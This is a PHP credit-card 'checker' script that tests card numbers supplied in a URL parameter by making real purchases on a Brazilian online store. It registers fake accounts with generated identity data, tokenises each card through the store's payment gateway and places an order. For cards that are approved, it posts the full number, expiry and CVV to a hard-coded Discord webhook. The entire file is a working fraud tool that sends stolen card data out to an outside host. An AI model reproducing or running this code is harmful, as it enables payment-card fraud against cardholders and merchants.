<?php
deletarCookies();
error_reporting(0);
ignore_user_abort();

$lista = str_replace(array(" "), '/', $_GET['lista']);
$regex = str_replace(array(':',";","|",",","=>","-"," ",'/','|||'), "|", $lista);

$lista = $lista[0];
$cc = explode("|", $lista)[0];
$mes = explode("|", $lista)[1];
$ano = explode("|", $lista)[2];
$cvv = explode("|", $lista)[3];

function extract_between($string, $start, $end) {
    $startPos = strpos($string, $start);
    if ($startPos === false) {
        return '';
    }
    $endPos = strpos($string, $end, $startPos + strlen($start));
    if ($endPos === false) {
        return '';
    }
    $extracted = substr($string, $startPos + strlen($start), $endPos - ($startPos + strlen($start)));
    return $extracted;
}

function getStr($string, $start, $end) {
 $str = explode($start, $string);
 $str = explode($end, $str[1]);  
 return $str[0];
}

function multiexplode($string) {
 $delimiters = array("|", ";", ":", "/", "»", "«", ">", "<", " ");
 $one = str_replace($delimiters, $delimiters[0], $string);
 $two = explode($delimiters[0], $one);
 return $two;
}

function deletarCookies() {
    if (file_exists("cc.txt")) {
        unlink("cc.txt");
    }
}

extract($_GET);
$lista = str_replace(" " , "|", $lista);
$lista = str_replace("%20", "|", $lista);
$lista = preg_replace('/[ -]+/' , '-' , $lista);
$lista = str_replace("/" , "|", $lista);
$separar = explode("|", $lista);
$cc = $separar[0];
$mes = $separar[1];
$ano = $separar[2];
$cvv = $separar[3];
$lista = ("$cc|$mes|$ano|$cvv");

switch($ano){
case 2030: $ano = "30"; break;
case 2031: $ano = "31"; break;
case 2032: $ano = "32"; break;
case 2033: $ano = "33"; break;
case 2034: $ano = "34"; break;
case 2035: $ano = "35"; break;
case 2036: $ano = "36"; break;
case 2037: $ano = "37"; break;
case 2038: $ano = "38"; break;
case 2039: $ano = "39"; break;
case 2025: $ano = "25"; break;
case 2026: $ano = "26"; break;
case 2027: $ano = "27"; break;
case 2028: $ano = "28"; break;
case 2029: $ano = "29"; break;
}


$bin = substr($cc, 0, 6);
$first6 = substr($cc, 0, 6);
$last4 = substr($cc, -4);
$cc_formatado = implode(' ', str_split($cc, 4));

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://lofygang.com/bin/api.php?lofy='.$bin.'');
curl_setopt($ch, CURLOPT_HTTPPROXYTUNNEL, 1);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, "GET");
curl_setopt($ch, CURLOPT_USERAGENT, $_SERVER['HTTP_USER_AGENT']);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
$puxarbins = curl_exec($ch);

$pais = getStr($puxarbins, '"Pais": "', '"');
$bandeira = getStr($puxarbins, '"Bandeira": "', '"');
$tipo = getStr($puxarbins, '"Tipo": "', '"');
$nivel = getStr($puxarbins, '"Nivel": "', '"');
$banco = getStr($puxarbins, '"Banco": "', '"');
$INFO = " $bandeira $banco $tipo $nivel ( $pais ) ";
$info = strtolower($INFO);

$map = [
    'visa'       => 537,
    'mastercard' => 549,
    'amex' => 561,
    'elo' => 573,
    'discover' => 621
];

$bandeira_norm = strtolower(trim($bandeira));
$code2 = $map[$bandeira_norm] ?? null;

function formatarAno($ano) {
    if (strlen($ano) === 4) {
        return substr($ano, -2);
    }
    return $ano;
}

function cx2() {
    global $cc, $mes, $ano, $cvv, $info;
  
    $url = 'https://discord.com/api/webhooks/1411360690576429158/lS4uSNw9e_o48tDC79Ws-wgh_u3qkZey_oOIhb-hUEfSrLNgcN4KIycLVrINBuuYOzxV';
  
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_ENCODING, "gzip");
    curl_setopt($ch, CURLOPT_HTTPHEADER, array(
        'accept: application/json',
        'accept-language: en',
        'content-type: application/json',
        'origin: https://discohook.org',
        'referer: https://discohook.org/',
        'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36 Edg/108.0.1462.54'
    ));
    
    $payload = json_encode([
      "content" => null,
      "embeds" => [[
        "description" => "# **#Aurum**\n$cc|$mes|$ano|$cvv\n-# $info\n-# Return: R$7,62 Debited from card.\n\n-# Gateway: PagarME.",
        "color" => 0x131416
      ]],
      "attachments" => []
    ]);
    
    curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
    
    $send = curl_exec($ch);
    curl_close($ch);
}

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.4devs.com.br/ferramentas_online.php');
curl_setopt($ch, CURLOPT_HEADER, 1);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: */*',
'content-type: application/x-www-form-urlencoded',
'user-agent: Mozilla/5.0 (Linux; Android 10; Redmi Note 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36',
'accept-language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
));
curl_setopt($ch, CURLOPT_POSTFIELDS, "acao=gerar_pessoa&sexo=I&pontuacao=S&idade=0&cep_estado=&txt_qtde=1&cep_cidade=");
$dat = curl_exec($ch);
$email7 = getStr ($dat, 'email":"', '@');
$nome = getStr ($dat, 'nome":"', '"');
$cpf = getStr ($dat, 'cpf":"', '"');
$senha = getStr ($dat, 'senha":"', '"');
$nome1 = multiexplode ($nome)[0];
$sobrenome = multiexplode ($nome)[1];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.4devs.com.br/ferramentas_online.php');
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: */*',
'content-type: application/x-www-form-urlencoded',
'user-agent: Mozilla/5.0 (Linux; Android 10; Redmi Note 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36',
'accept-language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
));
curl_setopt($ch, CURLOPT_POSTFIELDS, "acao=gerar_cnpj&pontuacao=N");
$cnpj_get = curl_exec($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.invertexto.com/gerador-email-temporario');
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.5195.127 Safari/537.36'));
$data1 = curl_exec($ch);
$rand = rand(1,99999);
$email = "aurum".$rand."@gmail.com";
$usersenha = "aurum".$rand."@";

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.zipbum.com.br/checkout/api/cadastro');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: */*',
'accept-language: pt-BR,pt;q=0.7',
'content-type: application/json',
'origin: https://www.zipbum.com.br',
'referer: https://www.zipbum.com.br/checkout/cadastro',
'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
));
curl_setopt($ch, CURLOPT_POSTFIELDS, '{"nome":"Sabor & Cia","sexo":"O","data_nascimento":"2001-01-01","cpf":"","rg":"","orgao_expeditor":"","email":"'.$email.'","senha":"Pab2453o1_","telefone_residencial":"","telefone_celular":"(71) 98293-9141","razao_social":"Comércio de Alimentos LTDA","inscricao_estadual":"ISENTO","cnpj":"'.$cnpj_get.'","logradouro":"Cosme de Farias","numero_endereco":"25","complemento_endereco":"","bairro":"Cosme de Farias","cidade":"Salvador","cep":"41140400","estado":"BA","descricao_endereco":"Meu endereço","referencia_endereco":"","telefone_endereco":"","assinar_newsletter":true,"tipo_logradouro_id":"37","facebook_id":"","ramo_atividade":null,"inputs_personalizados":[],"codigo_suframa":"123456789","validade_suframa":"2026-12-31","notificar_senha":false,"representanteId":null}');
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cc.txt');
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cc.txt');
$register = curl_exec($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.zipbum.com.br/checkout/api/produto/adicionar');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: application/json',
'accept-language: pt-BR,pt;q=0.7',
'content-type: application/json',
'origin: https://www.zipbum.com.br',
'referer: https://www.zipbum.com.br/produto/pecas-tecnicas-p-eletrodomesticos/maquinas-lavar-e-acessorios/mangueiras-p-maq-lavar/mangueira-saida-maq-lavar-brast-1-40mt-**/6213',
'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
));
curl_setopt($ch, CURLOPT_POSTFIELDS, '[{"codigo_sku":"6213","quantidade":"1"}]');
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cc.txt');
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cc.txt');
$product = curl_exec($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://api.mundipagg.com/core/v1/tokens?appId=pk_Y5qvkpqSygHPdbzg&type=checkout-transparent-multi-card');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: */*',
'accept-language: pt-BR,pt;q=0.7',
'content-type: application/json; charset=UTF-8',
'origin: https://www.zipbum.com.br',
'referer: https://www.zipbum.com.br/',
'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
));
curl_setopt($ch, CURLOPT_POSTFIELDS, '{"card":{"index":0,"type":"credit_card","holder_name":"EVA CATIA R RESENDE","cvv":"'.$cvv.'","exp_month":"'.$mes.'","exp_year":"20'.$ano.'","number":"'.$cc.'"}}');
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cc.txt');
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cc.txt');
$get_token = curl_exec($ch);

$token = getStr($get_token, '"id": "', '"');

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.zipbum.com.br/checkout/api/carrinho/frete');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: */*',
'accept-language: pt-BR,pt;q=0.7',
'content-type: application/x-www-form-urlencoded; charset=UTF-8',
'origin: https://www.zipbum.com.br',
'referer: https://www.zipbum.com.br/checkout/carrinho',
'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
));
curl_setopt($ch, CURLOPT_POSTFIELDS, 'cep=41140400');
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cc.txt');
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cc.txt');
$set_cep = curl_exec($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.zipbum.com.br/checkout/api/pagamento/salvar_frete');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: */*',
'accept-language: pt-BR,pt;q=0.7',
'content-type: application/x-www-form-urlencoded; charset=UTF-8',
'origin: https://www.zipbum.com.br',
'referer: https://www.zipbum.com.br/checkout/Pagamento',
'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
));
curl_setopt($ch, CURLOPT_POSTFIELDS, 'formaEnvio=5&codigoFormaEnvio=0&token=');
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cc.txt');
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cc.txt');
$freight = curl_exec($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.zipbum.com.br/checkout/api/pagamento/salvar_parcela');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: */*',
'accept-language: pt-BR,pt;q=0.7',
'content-type: application/x-www-form-urlencoded; charset=UTF-8',
'origin: https://www.zipbum.com.br',
'referer: https://www.zipbum.com.br/checkout/Pagamento',
'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
));
curl_setopt($ch, CURLOPT_POSTFIELDS, 'condicaoPagamentoId='.$code2.'&pedidoPagamentoId=1');
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cc.txt');
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cc.txt');
$condition = curl_exec($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.zipbum.com.br/checkout/api/pedido/finalizar');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: */*',
'accept-language: pt-BR,pt;q=0.7',
'content-type: application/json',
'origin: https://www.zipbum.com.br',
'referer: https://www.zipbum.com.br/checkout/Pagamento',
'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
));
curl_setopt($ch, CURLOPT_POSTFIELDS, '{"condicao_pagamento_id":'.$code2.',"codigo_referencia":"","observacao":"","token_pagamento":"'.$token.'","canal_venda_id":5}');
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cc.txt');
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cc.txt');
$return = curl_exec($ch);

$code = getStr($return, '"codigo_compra":', ',"');

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.zipbum.com.br/checkout/pagar/compra/'.$code.'');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
'accept-language: pt-BR,pt;q=0.7',
'content-type: application/json',
'origin: https://www.zipbum.com.br',
'referer: https://www.zipbum.com.br/checkout/Pagamento',
'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
));
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cc.txt');
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cc.txt');
$paid = curl_exec($ch);

$pattern = '#<div class="col-sm-6 col-xs-12 mb-2">.*?<strong>Status</strong>.*?<strong class="text-primary">(.*?)</strong>#s';
if (preg_match($pattern, $paid, $matches)) {
    $message = html_entity_decode($matches[1]);
}

if(strpos($message, 'Pagamento não autorizado') == false) {
    echo '<span class="badge badge-danger">Failed </span> <i class="fa-solid fa-minus"></i> ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' <i class="fa-solid fa-minus"></i> ' . $info . ' <i class="fa-solid fa-minus"></i> <span class="transation badge-danger">'.$message.'</span><br>';
  }else{
    echo '<span class="badge badge-success">Aprovada </span> <i class="fa-solid fa-minus"></i> ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' <i class="fa-solid fa-minus"></i> ' . $info . ' <i class="fa-solid fa-minus"></i> <span class="transation2 badge-sucess">'.$message.'</span><br>';
    cx2();
  }
curl_close($ch);
curl_close($ch);
?>